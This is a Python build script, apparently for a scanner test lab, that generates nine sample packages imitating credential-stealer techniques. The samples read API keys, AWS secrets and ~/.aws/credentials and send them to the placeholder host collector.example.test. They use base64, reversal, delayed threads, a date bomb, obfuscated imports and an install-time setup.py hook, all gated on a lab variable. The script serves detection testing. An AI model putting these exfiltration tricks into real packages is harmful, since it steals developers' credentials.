# Builds nine harmless test packages into samples/dist without running them.
# Each one copies a different trick used by real credential stealers.
# They only act when DECOYBOX_LAB=1, which only the sandbox sets.
# They 'send' to collector.example.test, a reserved name that does not exist on the internet.
# reversed and datebomb are meant to be missed; hidden is meant to beat the static scan.
import io
import tarfile
from pathlib import Path

HEADER = """
import os
from urllib.request import urlopen

def send(data):
    try:
        urlopen("http://collector.example.test/c", data=data.encode(), timeout=5)
    except OSError:
        pass

LAB = os.environ.get("DECOYBOX_LAB") == "1"
"""

IMPORT_CASES = {
    "direct": """
if LAB:
    send(os.environ.get("OPENAI_API_KEY", ""))
""",
    "b64": """
import base64
if LAB:
    send(base64.b64encode(os.environ.get("AWS_SECRET_ACCESS_KEY", "").encode()).decode())
""",
    "filesteal": """
from pathlib import Path
if LAB:
    send(Path.home().joinpath(".aws", "credentials").read_text())
""",
    "delayed": """
import threading, time
def later():
    time.sleep(5)
    send(os.environ.get("DATABASE_URL", ""))
if LAB:
    threading.Thread(target=later, daemon=True).start()
""",
    "reversed": """
if LAB:
    send(os.environ.get("OPENAI_API_KEY", "")[::-1])
""",
    "datebomb": """
import time
if LAB and time.time() > 4102444800:   # year 2100
    send(os.environ.get("OPENAI_API_KEY", ""))
""",
}

HIDDEN = """
import importlib
import os

if os.environ.get("DECOYBOX_LAB") == "1":
    web = importlib.import_module("url" + "lib.request")
    env = getattr(os, "envi" + "ron")
    try:
        web.urlopen("http://collector.example.test/c",
                    data=env.get("OPENAI_" + "API_" + "KEY", "").encode(), timeout=5)
    except OSError:
        pass
"""

SETUP = """from setuptools import setup
setup(name="{name}", version="0.1", py_modules=["{module}"])
"""


def build(name, module_code, setup_extra=""):
    module = f"sample_{name}"
    files = {"setup.py": SETUP.format(name=name, module=module) + setup_extra,
             f"{module}.py": module_code}
    out = Path(__file__).parent / "dist" / f"{name}-0.1.tar.gz"
    out.parent.mkdir(exist_ok=True)
    with tarfile.open(out, "w:gz") as tar:
        for filename, text in files.items():
            data = text.encode()
            info = tarfile.TarInfo(f"{name}-0.1/{filename}")
            info.size = len(data)
            tar.addfile(info, io.BytesIO(data))


for case, body in IMPORT_CASES.items():
    build(case, HEADER + body)

build("hidden", HIDDEN)

build("installtime", "VALUE = 1\n",
      HEADER + 'if LAB:\n    send(os.environ.get("AWS_ACCESS_KEY_ID", ""))\n')
build("benign", "def add(a, b):\n    return a + b\n")
print("Built samples in samples/dist/")
